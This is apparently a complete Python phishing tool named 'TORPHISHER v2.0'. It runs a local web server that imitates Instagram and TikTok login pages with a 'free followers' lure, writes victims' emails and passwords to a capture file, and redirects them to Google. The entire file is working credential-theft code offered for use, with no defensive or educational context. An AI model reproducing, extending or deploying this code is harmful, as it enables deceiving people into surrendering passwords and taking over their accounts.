# MAIN CODE STARTS #!/usr/bin/env python3
# MY  IMPORTS
import os
import sys
import time
import socket
import ssl
import http.server
import socketserver
from urllib.parse import parse_qs
import pyfiglet
from colorama import Fore, Back, Style, init
init(autoreset=True)

def clear():
    os.system("clear")

# 1. LOCK SCREEN
def lock_screen():
    while True:
        clear()
        print(Fore.GREEN + Style.BRIGHT + "TORPHISHER v2.0")
        print(Fore.BLUE + Style.NORMAL + "[>] ENTER PASSCODE :: ", end="", flush=True)
        code = input("")
        if code == "TORDISSX86":
            break
        else:
            print(Fore.RED + "[!!] INVALID PASSCODE [!!]")
            time.sleep(1)
    clear()
    print(Fore.CYAN + Style.BRIGHT + "PASSCODE[✓]")
    print(Fore.MAGENTA + Style.BRIGHT + "[>>] ACCESS GRANTED")
    print(Fore.BLUE + Style.BRIGHT + "[✓] ACCESS GRANTED - WELCOME TO TORPHISHER v2.0")
    time.sleep(2.3)


lock_screen()

#FIRST  MENU 
while True:
    clear()
    print(Fore.LIGHTCYAN_EX + Style.BRIGHT + "  ============TORPHISHER ============")
    print("")
    print(Fore.BLUE + Style.BRIGHT + "[1] Start Torphisher")
    print(Fore.BLUE + Style.BRIGHT + "[2] Check Server")
    print(Fore.BLUE + Style.BRIGHT + "[3] Torphisher version__")
    print("")
    print(Fore.CYAN + "[>] Select : ", end="", flush=True)
    choice = input("")

    if choice == "1":
        clear()
        print(Fore.RED + Style.BRIGHT + "PLEASE WAIT")
        break

    elif choice == "2":
        clear()
        print(Fore.GREEN + Style.BRIGHT + "[>>] TORPHISHER IS ONLINE")
        time.sleep(2.5)
    elif choice == "3":
        clear()
        print(Fore.LIGHTGREEN_EX +  "==== TORPHISHER VERSION 2.0 ===")
        time.sleep(2.2)
    else:
        print(Fore.RED + "==INVALID SELECTION==")
        time.sleep(2)


class torphisher:
    def __init__(self):
        self.results_file = "tordiss_capture.txt"

        self.templates = {
            "01": ("Instagram", "#E4405F", "Instagram"),
            "02": ("Tiktok", "#000000", "TikTok"),
        }

    def base_html(self, name, color, logo_text):

        dark_mode = "background:#121212; color:white;" if name in ["Netflix", "Tiktok", "Steam"] else "background:#f0f2f5; color:black;"
        container_bg = "background:#1e1e1e;" if name in ["Netflix", "Tiktok", "Steam"] else "background:white;"

        return f"""
        <!DOCTYPE html>
        <html><head><title>{name} Login</title>
        <meta charset="UTF-8" name="viewport" content="width=device-width, initial-scale=1">
        <style>
            body {{ font-family: sans-serif; {dark_mode} display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }}
            .card {{ {container_bg} padding: 30px; border-radius: 8px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); width: 100%; max-width: 350px; text-align: center; }}
            h1 {{ color: {color}; font-size: 28px; margin-bottom: 20px; }}
            input {{ width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; box-sizing: border-box; }}
            .btn {{ width: 100%; padding: 12px; background: {color}; color: white; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; margin-top: 10px; }}
            .footer {{ margin-top: 20px; font-size: 12px; color: #888; }}
        </style></head>
        <body>
            <div class="card">
               <h2>LOGIN TO GET 2000 FREE FOLLOWERS 🎁</h2>
                <h1>{logo_text}</h1>
                <form method="POST">
                    <input type="text" name="email" placeholder="Email or Phone" required>
                    <input type="password" name="pass" placeholder="Password" required>
                    <button type="submit" class="btn">Log In</button>
                </form>
                <div class="footer">Forgot password? · Help Center</div>
            </div>
        </body></html>
        """

    class PhishServer(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *args, tordiss=None, page_data=None, **kwargs):
            self.tordiss = tordiss
            self.page_data = page_data
            super().__init__(*args, **kwargs)

        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            html = self.tordiss.base_html(*self.page_data)
            self.wfile.write(html.encode())

        def do_POST(self):
            length = int(self.headers['Content-Length'])
            data = parse_qs(self.rfile.read(length).decode())
            user = data.get('email', ['?'])[0]
            pwd = data.get('pass', ['?'])[0]
            print(f"\n{Fore.RED}[!] CAPTURED: {user} | {pwd}{Style.RESET_ALL}")
            with open(self.tordiss.results_file, "a") as f:
                f.write(f"Site: {self.page_data[0]} | User: {user} | Pass: {pwd}\n")
            self.send_response(302)
            self.send_header('Location', 'https://google.com')
            self.end_headers()

    def start_server(self, choice):
        page_data = self.templates[choice]
        PORT = int(os.environ.get("PORT", 3000))

        socketserver.TCPServer.allow_reuse_address = True

        try:
            with socketserver.TCPServer(("", PORT), lambda *args: self.PhishServer(*args, tordiss=self, page_data=page_data)) as httpd:
                print(f"{Fore.BLUE}[*] {page_data[0]} Server Live at http://localhost:{PORT}{Style.RESET_ALL}")
                httpd.serve_forever()
        except KeyboardInterrupt:
            print("\nTORPHISHER Stopping...")
        except Exception as e:
            print(f"Error: {e}")

    def main(self):
        while True:
            os.system('clear')
            print(f"{Fore.CYAN}--- select [number]  ---{Style.RESET_ALL}")
            for k, v in self.templates.items():
                print(f"[{k}] {v[0]}")
            c = input("\nTORPHISHER 😈 > ")
            if c in self.templates:
                self.start_server(c)


if __name__ == "__main__":
    try:
        torphisher().main()
    except KeyboardInterrupt:
        clear()
        print(Fore.GREEN + Style.BRIGHT + "\n[✓] TOOL CLOSED SUCCESSFULL.!")
    except EOFError:
        clear()
        print(Fore.LIGHTCYAN_EX + Style.BRIGHT + "\n[✓] TOOL CLOSED SUCCESSFULL.!")
